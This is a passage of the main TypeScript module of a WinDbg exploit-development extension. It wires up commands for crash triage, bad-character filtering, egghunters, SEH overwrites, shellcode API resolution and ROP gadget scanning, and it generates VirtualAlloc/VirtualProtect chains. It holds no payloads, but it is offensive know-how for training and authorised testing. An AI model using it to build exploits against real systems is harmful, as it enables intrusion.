/*
Shellcode helper usage:
dx @$osed().sc.peb()
dx @$osed().sc.modules()
dx @$osed().sc.module_pages("kernel32")
dx @$osed().sc.page_summary("kernel32")
dx @$osed().sc.base("kernel")
dx @$osed().sc.pe("kernel32")
dx @$osed().sc.exports("kernel32")
dx @$osed().sc.resolve("kernel32","WinExec")
dx @$osed().sc.hashes("kernel32")
dx @$osed().sc.hashes("kernel32","crc32")
dx @$osed().sc.hash("WinExec","ROR13")
dx @$osed().sc.hashresolve("kernel32",0x7c0dfcaa)
dx @$osed().sc.algorithms()
dx @$osed().sc.exportdir("kernel32")
dx @$osed().sc.export("kernel32","GetProcAddress")
dx @$osed().sc.exportat("kernel32",842)
dx @$osed().sc.exportwalk("kernel32","GetProcAddress")
dx @$osed().sc.exportwalk("kernel32","GetProcAddress",true)
dx @$osed().sc.iat()
dx @$osed().sc.iat("app.exe")
dx @$osed().sc.iat_find("VirtualAlloc")
dx @$osed().sc.iat_ptr("app.exe","VirtualAlloc")
*/

import { Command, CommandRegistry, CommandResult } from "./core/registry";
import { createPatternCommands } from "./commands/pattern";
import { createBadcharsCommand, createBadcharArrayCommand, createBadcharFindCommand } from "./commands/badchars";
import { createEgghunterCommand } from "./commands/egghunter";
import { createSehCommand } from "./commands/seh";
import { createModulesCommand } from "./commands/modules";
import { createRopCommands } from "./commands/rop";
import { createPivotCommand } from "./commands/pivot";
import { createHelpCommand } from "./commands/help";
import { createReloadCommand } from "./commands/reload";
import { createSehPprCommand } from "./commands/seh_ppr";
import { createExploitCommand } from "./commands/exploit";
import { createTriageCommand } from "./commands/triage";
import { createFindMspCommand } from "./commands/findmsp";
import { createFindPtrCommand } from "./commands/find_ptr";
import { createEncodeCommand } from "./commands/encode";
import { createNopCommand } from "./commands/nop";
import { createRopTemplateCommand } from "./commands/rop_template";
import { createCodeCavesCommand } from "./commands/code_caves";
import { createFmtCommands } from "./commands/fmtstr";
import { createShellcodeNamespace } from "./shellcode";
import { rankApiCandidates, buildBestApiResolution, buildCapabilityIndexFromRpPlusText, buildCapabilityIndexFromSequences, classifyPivotSource, dwordIsByteSafe, emissionRows, exportCorpus, filterCorpusByBadchars, firstKnownAddress, fixRetImmPadding, formatChainPython, formatExportPython, gadgetSequence, hex32, importCorpus, mergeCapabilityIndexes, normalizeExploitStrategy, planExploitStrategy, planRegisterSetup, planVirtualAlloc, planVirtualAllocFrame, planVirtualProtect, planVirtualProtectFrame, planWriteProcessMemory, planWriteProcessMemoryFrame, planRegisterSetupPacking, planWriteFrame, planSlotDispatch, retImmBytes, validateCorpus, type CorpusFingerprint, type ImportedCorpus, type FrameWord, type SlotDispatchPlan, RankedSemanticEmitter, solveValue, solveAllRecipes, gadgetEffects, strategyPlanRows, summarizeCapabilities, synthesize, synthesisRows, type ApiResolutionMode, type CapabilityIndex, type ChainTarget, type ControlMechanism, type EmissionResult, type ExploitState, type ExportableEmission, type ExportableSynthesis, type FlatFramePlan, type RegisterState, type RopQuery, type RopStrategyPlan, type SynthesisResult, type ValueRecipe, type VirtualAllocFrameParams, type VirtualAllocParams, type VirtualProtectFrameParams, type VirtualProtectParams, type WriteProcessMemoryFrameParams, type WriteProcessMemoryParams } from "./rop";
import { buildExploitFrame } from "./rop/exploit_frame";
import { verifyChain, parseManualChain, type VerificationReport } from "./rop/chain_verifier";
import { discoverLiveGadgets, type LiveDiscoveryOptions } from "./analysis/live_gadgets";
import { findModuleByAddress, listModulesWithMitigations } from "./commands/modules";
import { sequencesFromLiveHits } from "./semantics/live-provider";
import { RPPlusProviderOptions } from "./semantics/rpplus-provider";
import { formatAddress } from "./core/output";
import * as out from "./core/output";
import { DxResult, toDxResult } from "./core/dx_result";
import { getPointerSize, tryReadMemory } from "./core/memory";
import { findHelpEntry, helpRows } from "./core/help_catalog";
import { createMemoryCommand } from "./commands/memory";
import { createLandingCommand, landingDxRows } from "./commands/landing";
import { createMathCommand } from "./commands/math";
import { createVersionCommand } from "./commands/version";
import { getVersionInfo } from "./core/version";
import { createStringCommands } from "./commands/strings";
import { createFindStackBytesCommand } from "./commands/find_stack_bytes";
import { createFindMemBytesCommand } from "./commands/find_mem_bytes";
import { createStackmapCommand } from "./commands/stackmap";
import { createLeakCommands } from "./commands/leak";
import type { SerializedLandingEvidence } from "./analysis/landing";
import { ProofController, ProofSessionStore, WinDbgProofAdapter, type ProofPlanInput } from "./rop/proof";
import { formatCorpusReport, type CorpusReportModule, type CorpusReportOrigin, type CorpusReportValidation } from "./rop/corpus_report";

declare const self: Record<string, unknown> | undefined;

type OsedApi = {
  [name: string]: unknown;
};

const registry = new CommandRegistry();
let osed: OsedApi = {};
let lastResult: CommandResult | undefined;
let currentRopCorpus: CapabilityIndex | undefined;
let pendingImportedCorpus: ImportedCorpus | undefined;
let corpusOrigin: CorpusReportOrigin = "rpplus";
let corpusValidation: CorpusReportValidation = "unknown";
let corpusBadchars: number[] | undefined;
let corpusGeneration = 0;
let nextRopPlanId = 1;
const ropPlans = new Map<number, { plan: RopStrategyPlan; generation: number }>();
interface CorpusModuleEntry {
  name: string;
  accepted: number;
  rejected: number;
  usable: boolean;
  reason?: string;
  /** Module base at scan time; used to detect a rebase (relaunch) that invalidates gadget addresses. */
  base?: bigint;
  aslr?: "enabled" | "disabled" | "unknown";
}
let corpusModules: CorpusModuleEntry[] = [];
const ropEmitter = new RankedSemanticEmitter();
let cachedExploitState: ExploitState | undefined;
// EIP overwrite offset captured by the most recent successful triage (from its
// cyclic/MSF pattern match). rop.generate falls back to this when the caller
// does not pass an explicit offset, so a triage -> generate flow carries it
// through instead of emitting `offset = 0  # TODO`.
let cachedEipOffset: number | undefined;
let proofSessionStore = new ProofSessionStore();
let lastGeneratedProofInput: ProofPlanInput | undefined;
const NO_ROP_CORPUS_MESSAGE = "No active ROP corpus. Run rop.scan(...) or rop.scan_live(...), or validate an imported corpus with rop.corpus.validate().";
const NO_EXPLOIT_STATE_MESSAGE = "No exploit state available. Run triage() first to capture crash state.";

function buildExploitStateFromTriage(findings: Record<string, unknown>): ExploitState {
  const control = findings.control as Record<string, unknown> | undefined;
  const stack = findings.stack as Record<string, unknown> | undefined;
  const seh = findings.seh as Record<string, unknown> | undefined;
  const badcharStats = findings.badchars as Array<{ byte: number; count: number }> | undefined;

  const ipControlled = control?.ipControlled === true;

  let mechanism: ControlMechanism = "saved-ret";
  if (seh?.overwritten === "yes") {
    mechanism = "seh";
  }

  const badchars = (badcharStats ?? [])
    .filter((entry) => typeof entry.byte === "number")
    .map((entry) => entry.byte & 0xff);

  const sp = stack?.sp;
  const spValue = sp !== undefined && sp !== null ? Number(sp) : undefined;

  const landing = stack?.landing as Record<string, unknown> | undefined;
  const landingBytes = landing?.bytes as number[] | undefined;
  const controlledAfterEsp = landingBytes?.length ?? 0;

  const registers: Partial<Record<string, RegisterState>> = {};
  const regEntries = (control as Record<string, unknown>)?.registers as Array<{ name: string; value: unknown }> | undefined;
  if (Array.isArray(regEntries)) {
    for (const entry of regEntries) {
      const name = entry.name?.toLowerCase();
      if (name && name !== "eip" && name !== "esp") {
        registers[name] = { kind: "unknown" };
      }
    }
  }

  return {
    control: {
      mechanism,
      instructionPointerControlled: ipControlled,
    },
    stack: {
      espAtControl: spValue,
      controlledBeforeEsp: 0,
      controlledAfterEsp,
      contiguousControlledBytes: controlledAfterEsp,
      readable: true,
      writable: true,
      executable: typeof (stack as Record<string, unknown>)?.stackExecutable === "boolean" ? (stack as Record<string, unknown>).stackExecutable as boolean : false,
    },
    registers,
    constraints: {
      badchars,
      apiResolution: "either",
    },
  };
}

function mergeExploitStateOverrides(base: ExploitState, overrides: Record<string, unknown>): ExploitState {
  const merged = { ...base };

  if (overrides.mechanism !== undefined) {
    merged.control = { ...merged.control, mechanism: String(overrides.mechanism) as ControlMechanism };
  }
  if (overrides.eipControlled !== undefined) {
    merged.control = { ...merged.control, instructionPointerControlled: Boolean(overrides.eipControlled) };
  }

  if (overrides.controlledBytesAfterEsp !== undefined) {
    merged.stack = { ...merged.stack, controlledAfterEsp: Number(overrides.controlledBytesAfterEsp), contiguousControlledBytes: Number(overrides.controlledBytesAfterEsp) };
  }
  if (overrides.controlledBytesBeforeEsp !== undefined) {
    merged.stack = { ...merged.stack, controlledBeforeEsp: Number(overrides.controlledBytesBeforeEsp) };
  }
  if (overrides.stackWritable !== undefined) {
    merged.stack = { ...merged.stack, writable: Boolean(overrides.stackWritable) };
  }
  if (overrides.stackExecutable !== undefined) {
    merged.stack = { ...merged.stack, executable: Boolean(overrides.stackExecutable) };
  }

  if (overrides.badchars !== undefined) {
    merged.constraints = { ...merged.constraints, badchars: parseHexByteList(overrides.badchars) as number[] };
  }
  if (overrides.apiResolution !== undefined) {
    const resolution = String(overrides.apiResolution).toLowerCase();
    if (resolution === "direct" || resolution === "iat" || resolution === "either") {
      merged.constraints = { ...merged.constraints, apiResolution: resolution };
    }
  }
  if (overrides.maximumPayloadLength !== undefined) {
    merged.constraints = { ...merged.constraints, maximumPayloadLength: Number(overrides.maximumPayloadLength) };
  }

  return merged;
}

function diagnoseModuleBadchars(moduleName: string, badchars: number[]): string | undefined {
  try {
    const modules = listModulesWithMitigations(moduleName);
    const mod = modules.find((m) => m.name.toLowerCase().includes(moduleName.toLowerCase()));
    if (!mod) return undefined;
    const badSet = new Set(badchars);
    const base = mod.base;
    const baseBytes: number[] = [];
    const pointerSize = getPointerSize();
    for (let i = 0; i < pointerSize; i++) {
      baseBytes.push(Number((base >> BigInt(i * 8)) & BigInt(0xff)));
    }
    const offending = baseBytes
      .map((b, i) => ({ byte: b, position: i }))
      .filter((entry) => badSet.has(entry.byte));
    if (offending.length === 0) return undefined;
    const baseHex = `0x${base.toString(16).toUpperCase().padStart(pointerSize * 2, "0")}`;
    const packed = baseBytes.map((b) => b.toString(16).toUpperCase().padStart(2, "0")).join(" ");
    const byByte = new Map<number, number[]>();
    for (const entry of offending) {
      const list = byByte.get(entry.byte) ?? [];
      list.push(entry.position);
      byByte.set(entry.byte, list);
    }
    const badSummary = [...byByte.entries()]
      .map(([byte, positions]) => {
        const hex = `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`;
        const posStr = positions.length === 1
          ? `offset ${positions[0]}`
          : positions.length === positions[positions.length - 1] - positions[0] + 1
            ? `offsets ${positions[0]}-${positions[positions.length - 1]}`
            : `offsets ${positions.join(",")}`;
        return `${hex} (${posStr})`;
      })
      .join(", ");
    return `${mod.name} base ${baseHex} | packed: ${packed} | bad bytes: ${badSummary}. No usable gadget addresses.`;
  } catch {
    return undefined;
  }
}

function invalidateCorpusPlans(): void {
  corpusGeneration++;
  ropPlans.clear();
  nextRopPlanId = 1;
}

function resetCorpusModules(): void {
  corpusModules = [];
}

function corpusReportModules(): CorpusReportModule[] {
  return corpusModules.map((module) => ({
    name: module.name,
    base: module.base,
    aslr: module.aslr ?? "unknown",
  }));
}

// Current live base of a module by name, or undefined for the "<all>" scan or
// an unresolved name. Used to capture scan-time bases and detect rebases.
function moduleInfoByName(name: string) {
  if (!name || name === "<all>") return undefined;
  const matches = listModulesWithMitigations(name);
  return matches.find((m) => m.name.toLowerCase() === name.toLowerCase()) ?? matches[0];
}

function moduleBaseByName(name: string): bigint | undefined {
  return moduleInfoByName(name)?.base;
}

// Predicate that returns false for addresses inside a module currently loaded
// off its preferred base (relocated → its address will differ next run), so
// gadget selection can prefer reliable, preferred-base modules. Enumerates the
// live module list once per build.
function buildStableAddressPredicate(): (address: bigint) => boolean {
  const relocated: Array<[bigint, bigint]> = [];
  for (const mod of listModulesWithMitigations()) {
    if (mod.preferredBase !== undefined && mod.preferredBase !== BigInt(0) && mod.base !== mod.preferredBase) {
      relocated.push([mod.base, mod.base + mod.size]);
    }
  }
  return (address: bigint) => !relocated.some(([lo, hi]) => address >= lo && address < hi);
}

// Modules whose current base differs from the base recorded when they were
// scanned — their gadget addresses in the corpus are stale and must not be used.
function corpusStaleModules(): Array<{ name: string; was: bigint; now: bigint | undefined }> {
  const tracked = corpusModules.filter((entry) => entry.base !== undefined);
  if (tracked.length === 0) return [];
  // Enumerate the live module list once. The tracked name is the (possibly short)
  // filter the user passed to scan_live, while the live module.Name is often a
  // full path — match the same substring way moduleBaseByName captured the base.
  const live = listModulesWithMitigations();
  const stale: Array<{ name: string; was: bigint; now: bigint | undefined }> = [];
  for (const entry of tracked) {
    const needle = entry.name.toLowerCase();
    const match = live.find((m) => m.name.toLowerCase() === needle)
      ?? live.find((m) => m.name.toLowerCase().includes(needle) || m.path.toLowerCase().includes(needle));
    const now = match?.base;
    if (now === undefined || now !== entry.base!) {
      stale.push({ name: entry.name, was: entry.base!, now });
    }
  }
  return stale;
}

function getGlobalObject(): Record<string, unknown> | undefined {
  if (typeof globalThis !== "undefined") {
    return globalThis as unknown as Record<string, unknown>;
  }
  if (typeof self !== "undefined") {
    return self as unknown as Record<string, unknown>;
  }
  return undefined;
}

function publishOsed(): void {
  const globalObject = getGlobalObject();
  if (globalObject) {
    globalObject.osed = osed;
  }
}

function writeProofText(path: string, content: string): void {
  const hostAny = host as unknown as {
    namespace?: { Debugger?: { Utility?: { FileSystem?: { CreateFile?: (path: string, disposition: string) => unknown } } } };
  };
  const raw = hostAny.namespace?.Debugger?.Utility?.FileSystem?.CreateFile?.(path, "CreateAlways");
  if (!raw) throw new Error("WinDbg host filesystem is unavailable.");
  const file = raw as { WriteBytes?: (bytes: Iterable<number>) => void; Close?: () => void };
  if (typeof file.WriteBytes !== "function") throw new Error("WinDbg host file does not support WriteBytes.");
  try {
    // WinDbg File objects are byte streams.  Do not assume a TextWriter is
    // available on every JS provider version.
    const bytes: number[] = [];
    for (let index = 0; index < content.length; index += 1) {
      let code = content.charCodeAt(index);
      if (code >= 0xd800 && code <= 0xdbff && index + 1 < content.length) {
        const low = content.charCodeAt(index + 1);
        if (low >= 0xdc00 && low <= 0xdfff) {
          code = 0x10000 + ((code - 0xd800) << 10) + (low - 0xdc00);
          index += 1;
        }
      }
      if (code <= 0x7f) bytes.push(code);
      else if (code <= 0x7ff) bytes.push(0xc0 | (code >> 6), 0x80 | (code & 0x3f));
      else if (code <= 0xffff) bytes.push(0xe0 | (code >> 12), 0x80 | ((code >> 6) & 0x3f), 0x80 | (code & 0x3f));
      else bytes.push(0xf0 | (code >> 18), 0x80 | ((code >> 12) & 0x3f), 0x80 | ((code >> 6) & 0x3f), 0x80 | (code & 0x3f));
    }
    file.WriteBytes(bytes);
  } finally {
    file.Close?.();
  }
}

function utf8ByteLength(content: string): number {
  let length = 0;
  for (let index = 0; index < content.length; index += 1) {
    const code = content.charCodeAt(index);
    if (code <= 0x7f) length += 1;
    else if (code <= 0x7ff) length += 2;
    else if (code >= 0xd800 && code <= 0xdbff && index + 1 < content.length
      && content.charCodeAt(index + 1) >= 0xdc00 && content.charCodeAt(index + 1) <= 0xdfff) {
      length += 4;
      index += 1;
    } else length += 3;
  }
  return length;
}

function readText(path: string): string {
  const hostAny = host as unknown as { namespace?: { Debugger?: { Utility?: { FileSystem?: { OpenFile?: (path: string) => unknown; CreateFile?: (path: string, disposition: string) => unknown } } } } };
  const fs = hostAny.namespace?.Debugger?.Utility?.FileSystem;
  const raw = fs?.OpenFile?.(path) ?? fs?.CreateFile?.(path, "OpenExisting");
  const file = raw as { ReadBytes?: (count: number) => unknown; Close?: () => void } | undefined;
  if (!file || typeof file.ReadBytes !== "function") throw new Error("WinDbg host filesystem read support is unavailable.");
  try {
    const bytes: number[] = [];
    for (;;) {
      const chunk = Array.from(file.ReadBytes(64 * 1024) as Iterable<unknown>, Number);
      if (chunk.length === 0) break;
      bytes.push(...chunk);
      if (chunk.length < 64 * 1024) break;
    }
    return String.fromCharCode(...bytes);
  } finally {
    file.Close?.();
  }
}

function fingerprintCorpus(index: CapabilityIndex): CorpusFingerprint {
  const modules = new Map<string, CorpusFingerprint["modules"][number]>();
  const samples: CorpusFingerprint["samples"] = [];
  const seen = new Set<number>();
  for (const gadget of index.gadgets) {
    for (const location of gadget.locations) {
      if (location.virtualAddress === undefined || seen.has(location.virtualAddress) || samples.length >= 128) continue;
      seen.add(location.virtualAddress);
      const address = BigInt(location.virtualAddress);
      const module = findModuleByAddress(address);
      if (!module) continue;
      const bytes = tryReadMemory(address, Math.min(16, Math.max(1, gadget.instructions.length * 4)));
      if (!bytes) continue;
      modules.set(`${module.name}\u0000${module.path}`, { name: module.name, path: module.path, base: Number(module.base), size: Number(module.size) });
      samples.push({ address: location.virtualAddress, bytes: [...bytes] });
    }
  }
  return { modules: [...modules.values()], samples };
}

function registerAll(): void {
  const commands: Command[] = [
    ...createPatternCommands(),
    createBadcharsCommand(),
    createBadcharArrayCommand(),
    createBadcharFindCommand(),
    createEgghunterCommand(),
    createSehCommand(),
    createModulesCommand(),
    ...createRopCommands(),
    createPivotCommand(),
    createSehPprCommand(),
    createTriageCommand(),
    createFindMspCommand(),
    createFindPtrCommand(),
    createMemoryCommand(),
    createFindMemBytesCommand(),
    createFindStackBytesCommand(),
    createLandingCommand(),
    createStackmapCommand(),
    ...createLeakCommands(),
    createMathCommand(),
    createVersionCommand(),
    ...createStringCommands(),
    createCodeCavesCommand(),
    createEncodeCommand(),
    createNopCommand(),
    createRopTemplateCommand(),
    ...createFmtCommands(),
    createExploitCommand(),
    createHelpCommand(registry),
    createReloadCommand(registry),
  ];

  for (const command of commands) {
    registry.register(command);
  }
}

function bindApi(): OsedApi {
  const api: OsedApi = {};
  const sc = createShellcodeNamespace();
  const invoke = (commandName: string, args: unknown[]) => {
    if (args.length === 1 && args[0] === "help") {
      const result = registry.execute("help", { command: commandName });
      lastResult = result;
      return result.success;
    }
    const result = registry.execute(commandName, normalizeInvocation(commandName, args));
    lastResult = result;
    if (commandName === "triage" && result.success && result.findings.length > 0) {
      const triageFindings = result.findings[0] as Record<string, unknown>;
      cachedExploitState = buildExploitStateFromTriage(triageFindings);
      const triageControl = triageFindings.control as Record<string, unknown> | undefined;
      const triageOffset = triageControl?.offset;
      cachedEipOffset = typeof triageOffset === "number" ? triageOffset : undefined;
    }
    if (!result.success) {
      for (const error of result.errors) {
        out.error(error);
      }
      const command = registry.get(commandName);
      if (command) {
        out.info(`Usage: ${command.usage}`);
      }
    }
    return result.success;
  };
  const setResult = (result: CommandResult): void => {
    lastResult = result;
  };

  const renderRows = (title: string, rows: Array<Record<string, string>>): void => {
    if (rows.length === 0) {
      return;
    }
    out.section(title);
    if (rows.length > 0 && "Error" in rows[0]) {
      out.error(rows[0].Error);
      return;
    }
    const keys = [...new Set(rows.flatMap((row) => Object.keys(row)))];
    out.table(keys.map((key) => ({ key, header: key })), rows);
  };

  const formatSet = (values: Set<unknown>): string => {
    return [...values].map((value) => String(value)).join(", ");
  };

  const formatSemanticField = (field: { confidence: string; values: { exact: Set<unknown>; conservative: Set<unknown>; unknown: boolean } }): string => {
    if (field.values.unknown) {
      return "unknown";
    }

    const parts: string[] = [];
    if (field.values.exact.size > 0) {
      parts.push(`exact=${formatSet(field.values.exact)}`);
    }
    if (field.values.conservative.size > 0) {
      parts.push(`conservative=${formatSet(field.values.conservative)}`);
    }
    return parts.length > 0 ? `${field.confidence.toLowerCase()}(${parts.join("; ")})` : "none";
  };

  const gadgetStackDisplay = (gadget: CapabilityIndex["gadgets"][number]): string => {
    if (gadget.categories.includes("STACK_PIVOT")) return "DYN";
    const field = gadget.semanticSummary.summary.stackDelta;
    if (field.values.unknown || field.values.conservative.size > 0 || field.values.exact.size !== 1) return "?";
    const value = [...field.values.exact][0];
    return value > 0 ? `+${value}` : String(value);
  };

  const primaryCapability = (gadget: CapabilityIndex["gadgets"][number]): string => {
    if (gadget.categories.includes("STACK_PIVOT")) return "STACK_PIVOT";
    return gadget.capabilities.find((capability) => capability.kind === "MEMORY_WRITE")?.kind
      ?? gadget.capabilities[0]?.kind
      ?? "?";
  };

  const queryRows = (query: RopQuery, verbose = false): Array<Record<string, string>> => {
    if (!currentRopCorpus) {
      return [{ Error: NO_ROP_CORPUS_MESSAGE }];
    }

    const gadgets = currentRopCorpus.query(query);
    const pointerSize = getPointerSize();
    return gadgets.map((gadget) => {
      const location = gadget.locations[0];
      const retN = retImmBytes(gadget);
      const compact = {
        Address: location?.virtualAddress !== undefined ? formatAddress(BigInt(location.virtualAddress), pointerSize) : "n/a",
        Sequence: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
        Capability: primaryCapability(gadget),
        RetN: retN < 0 ? "?" : retN === 0 ? "0" : `${retN}`,
        Stack: gadgetStackDisplay(gadget),
        Score: gadget.score.toString(),
      };
      if (!verbose) return compact;
      return {
        ...compact,
        Module: location?.module ?? "n/a",
        Terminator: [...gadget.semanticSummary.summary.flowEffects.values.exact].join(", ") || "none",
        Reads: formatSemanticField(gadget.semanticSummary.summary.reads),
        Writes: formatSemanticField(gadget.semanticSummary.summary.writes),
        MemoryReads: formatSemanticField(gadget.semanticSummary.summary.memoryReads),
        MemoryWrites: formatSemanticField(gadget.semanticSummary.summary.memoryWrites),
        StackDelta: formatSemanticField(gadget.semanticSummary.summary.stackDelta),
        Capabilities: gadget.capabilities.map((capability) => capability.kind).join(", "),
      };
    });
  };

  const capabilityRows = (): Array<Record<string, string>> => {
    if (!currentRopCorpus) {
      return [{ Error: NO_ROP_CORPUS_MESSAGE }];
    }
    return summarizeCapabilities(currentRopCorpus);
  };

  const emitNextSteps = (command: string, success: boolean): void => {
    if (!success) return;
    const hints: Record<string, string[]> = {
      "rop.scan_live": [
        "Next: rop.query({capability: \"LOAD_REGISTER\"})  — search the corpus",
        "      rop.capabilities()  — summarize available primitives",
        "      rop.generate({api: \"auto\"})  — auto-build a chain",
      ],
      "rop.generate": [
        "Next: rop.memory_plan()  — visualize the chain stack layout",
        "      rop.verify()  — check chain structure and side effects",
        "      rop.build({path: \"exploit.py\"})  — save as Python",
      ],
      "rop.verify": [
        "Next: rop.prove()  — trace chain execution in WinDbg",
        "      rop.chain_edit(step, addr)  — fix a failing gadget",
        "      rop.memory_plan()  — inspect the stack layout",
      ],
      "rop.build": [
        "Next: rop.verify()  — check chain structure and side effects",
        "      rop.prove()  — trace execution in WinDbg",
      ],
    };
    const lines = hints[command];
    if (lines) {
      out.print("");
      for (const line of lines) out.info(line);
    }
  };

  const helperHelp = (name: string): DxResult => {
    const entry = findHelpEntry(name);
    const rows = entry ? helpRows(entry) : [{ Error: `Unknown helper '${name}'.` }];
    renderRows(`Help: ${name}`, rows);
    setResult({
      command: "help",
      args: { command: name },
      success: entry !== undefined,
      findings: rows,
      warnings: [],
      errors: entry ? [] : [`Unknown helper '${name}'.`],
    });
    return toDxResult(`Help: ${name}`, rows);
  };

  // Refuse to emit gadgets when a scanned module has rebased since scan time —
  // its addresses now point at the wrong memory. Returns an error DxResult to
  // return early, or undefined when the corpus is still valid.
  const warnIfCorpusStale = (): void => {
    const stale = corpusStaleModules();
    if (stale.length > 0) {
      const names = stale.map((s) => s.name).join(", ");
      out.warn(`Corpus may be stale — ${names} rebased since scan. Run rop.corpus.rescan() to update.`);
    }
  };

  const staleCorpusGuard = (title: string, command: string): DxResult | undefined => {
    const stale = corpusStaleModules();
    if (stale.length === 0) return undefined;
    const detail = stale
      .map((s) => `${s.name} ${hex32(s.was)} -> ${s.now !== undefined ? hex32(s.now) : "not loaded"}`)
      .join("; ");
    const message = `Corpus is STALE — module(s) rebased since scan: ${detail}. These non-ASLR modules relocated (e.g. after a target relaunch), so the corpus's gadget addresses now point at the wrong memory. Re-run rop.scan_live(...) for them before building a chain.`;
    const rows = [{ Error: message }];
    renderRows(title, rows);
    setResult({ command, args: {}, success: false, findings: [], warnings: [], errors: [message] });
    return toDxResult(title, rows);
  };

  const scanCorpus = (text: string, options: RPPlusProviderOptions = {}, badchars?: number[]): DxResult => {
    pendingImportedCorpus = undefined;
    corpusOrigin = "rpplus";
    corpusValidation = "unknown";
    corpusBadchars = badchars ? [...badchars] : [];
    invalidateCorpusPlans();
    resetCorpusModules();
    const raw = buildCapabilityIndexFromRpPlusText(text, options);
    const warnings: string[] = [];
    let filteredCount = 0;
    if (badchars && badchars.length > 0) {
      const { filtered, removedCount } = filterCorpusByBadchars(raw, badchars);
      filteredCount = removedCount;
      currentRopCorpus = filtered;
      if (removedCount > 0) {
        const byteList = badchars.map((b) => `0x${(b & 0xff).toString(16).toUpperCase().padStart(2, "0")}`).join(" ");
        warnings.push(`${removedCount} gadget(s) filtered — address contains badchar(s): ${byteList}`);
      }
    } else {
      currentRopCorpus = raw;
    }
    const rows = summarizeCapabilities(currentRopCorpus);
    out.section("ROP Corpus Loaded");
    out.info(`Gadgets: ${currentRopCorpus.gadgets.length}`);
    if (filteredCount > 0) out.info(`Filtered: ${filteredCount} (badchar address)`);
    out.info(`Capabilities: ${rows.length}`);
    for (const w of warnings) out.warn(w);
    setResult({
      command: "rop.scan",
      args: { text, ...options },
      success: true,
      findings: [{ gadgets: currentRopCorpus.gadgets.length, capabilities: rows.length, filtered: filteredCount }],
      warnings,
      errors: [],
    });
    return toDxResult("ROP Corpus Loaded", [
      { Corpus: "loaded", Gadgets: currentRopCorpus.gadgets.length.toString(), Filtered: filteredCount.toString(), Capabilities: rows.length.toString() },
    ]);
  };

  const scanLiveCorpus = (
    modules: Array<string | undefined>,
    options: Omit<LiveDiscoveryOptions, "module">,
    append: boolean,
  ): DxResult => {
    pendingImportedCorpus = undefined;
    corpusOrigin = "live";
    corpusValidation = "sampled";
    corpusBadchars = Array.isArray(options.badchars) ? [...options.badchars] : [];
    const discoveries = modules.map((module) => discoverLiveGadgets({ ...options, module }));
    const discoveredIndexes = discoveries.map((discovery) =>
      buildCapabilityIndexFromSequences(sequencesFromLiveHits(discovery.hits)));
    invalidateCorpusPlans();
    if (!append) resetCorpusModules();
    const indexes = append && currentRopCorpus
      ? [currentRopCorpus, ...discoveredIndexes]
      : discoveredIndexes;
    currentRopCorpus = mergeCapabilityIndexes(indexes);
    const capRows = summarizeCapabilities(currentRopCorpus);
    const stats = discoveries.reduce(
      (total, discovery) => ({
        patterns: total.patterns + discovery.stats.patterns,
        scanned: total.scanned + discovery.stats.scanned,
        discovered: total.discovered + discovery.stats.discovered,
        rejected: total.rejected + discovery.stats.rejected,
        backwardTerminators: total.backwardTerminators + (discovery.stats.backwardTerminators ?? 0),
        backwardDispatch: total.backwardDispatch + (discovery.stats.backwardDispatch ?? 0),
        backwardNonSequentialRejected: total.backwardNonSequentialRejected + (discovery.stats.backwardNonSequentialRejected ?? 0),
        backwardGadgets: total.backwardGadgets + (discovery.stats.backwardGadgets ?? 0),
        backwardRawCandidates: total.backwardRawCandidates + (discovery.stats.backwardRawCandidates ?? 0),
        backwardFiltered: total.backwardFiltered + (discovery.stats.backwardFiltered ?? 0),
        backwardLimit: total.backwardLimit + (discovery.stats.backwardLimit ?? 0),
        backwardComplete: Math.min(total.backwardComplete, discovery.stats.backwardComplete ?? 1),
      }),
      { patterns: 0, scanned: 0, discovered: 0, rejected: 0, backwardTerminators: 0, backwardDispatch: 0, backwardNonSequentialRejected: 0, backwardGadgets: 0, backwardRawCandidates: 0, backwardFiltered: 0, backwardLimit: 0, backwardComplete: 1 },
    );
    const warnings = discoveries.flatMap((discovery) => discovery.warnings);
    const badcharsArray = Array.isArray(options.badchars) ? options.badchars : [];
    for (let i = 0; i < modules.length; i++) {
      const mod = modules[i];
      const disc = discoveries[i];
      const accepted = disc.stats.discovered;
      const rejected = disc.stats.rejected;
      let reason: string | undefined;
      if (mod && disc.stats.scanned > 0 && accepted === 0 && badcharsArray.length > 0) {
        reason = diagnoseModuleBadchars(mod, badcharsArray);
        if (reason) warnings.push(reason);
      }
      const modName = mod ?? "<all>";
      const moduleInfo = moduleInfoByName(modName);
      const base = moduleInfo?.base;
      const existing = corpusModules.find((m) => m.name === modName);
      if (existing) {
        existing.accepted = accepted;
        existing.rejected = rejected;
        existing.usable = accepted > 0;
        existing.reason = reason;
        existing.base = base;
        existing.aslr = moduleInfo?.aslr;
      } else {
        corpusModules.push({
          name: modName,
          accepted,
          rejected,
          usable: accepted > 0,
          reason,
          base,
          aslr: moduleInfo?.aslr,
        });
      }
    }

    out.section("Module Scan");
    for (let i = 0; i < modules.length; i++) {
      const mod = modules[i] ?? "<all>";
      const disc = discoveries[i];
      const accepted = disc.stats.discovered;
      const rejected = disc.stats.rejected;
      out.info(`${mod}: ${accepted} raw gadgets accepted, ${rejected} rejected`);
    }

    out.section("Corpus Summary");
    out.info(`Mode: ${append ? "append" : "replace"}`);
    out.info(`Modules: ${corpusModules.map((m) => m.name).join(", ")}`);
    out.info(`Semantic gadgets: ${currentRopCorpus.gadgets.length} (deduplicated)`);
    out.info(`Capabilities: ${capRows.length}`);
    if (stats.backwardTerminators > 0) {
      out.info(`Backward scan: ${stats.backwardTerminators} RET terminators | ${stats.backwardDispatch} dispatch candidates | ${stats.backwardRawCandidates}/${stats.backwardLimit} raw candidates | ${stats.backwardGadgets} accepted | ${stats.backwardFiltered} filtered | ${stats.backwardNonSequentialRejected} non-sequential RET paths excluded | complete: ${stats.backwardComplete === 1 ? "yes" : "no (candidate limit reached)"}`);
    }

    for (const warning of warnings) {
      out.warn(warning);
    }

    setResult({
      command: "rop.scan_live",
      args: { modules, append, ...options },
      success: true,
      findings: [{ modules: corpusModules.length, gadgets: currentRopCorpus.gadgets.length, capabilities: capRows.length, ...stats }],
      warnings,
      errors: [],
    });
    emitNextSteps("rop.scan_live", true);
    const uniqueModuleNames = corpusModules.map((m) => m.name).join(", ");
    return toDxResult("Live ROP Corpus", [
      ...modules.map((mod, i) => {
        const disc = discoveries[i];
        return {
          Section: "Module Scan",
          Module: mod ?? "<all>",
          "Raw Accepted": disc.stats.discovered.toString(),
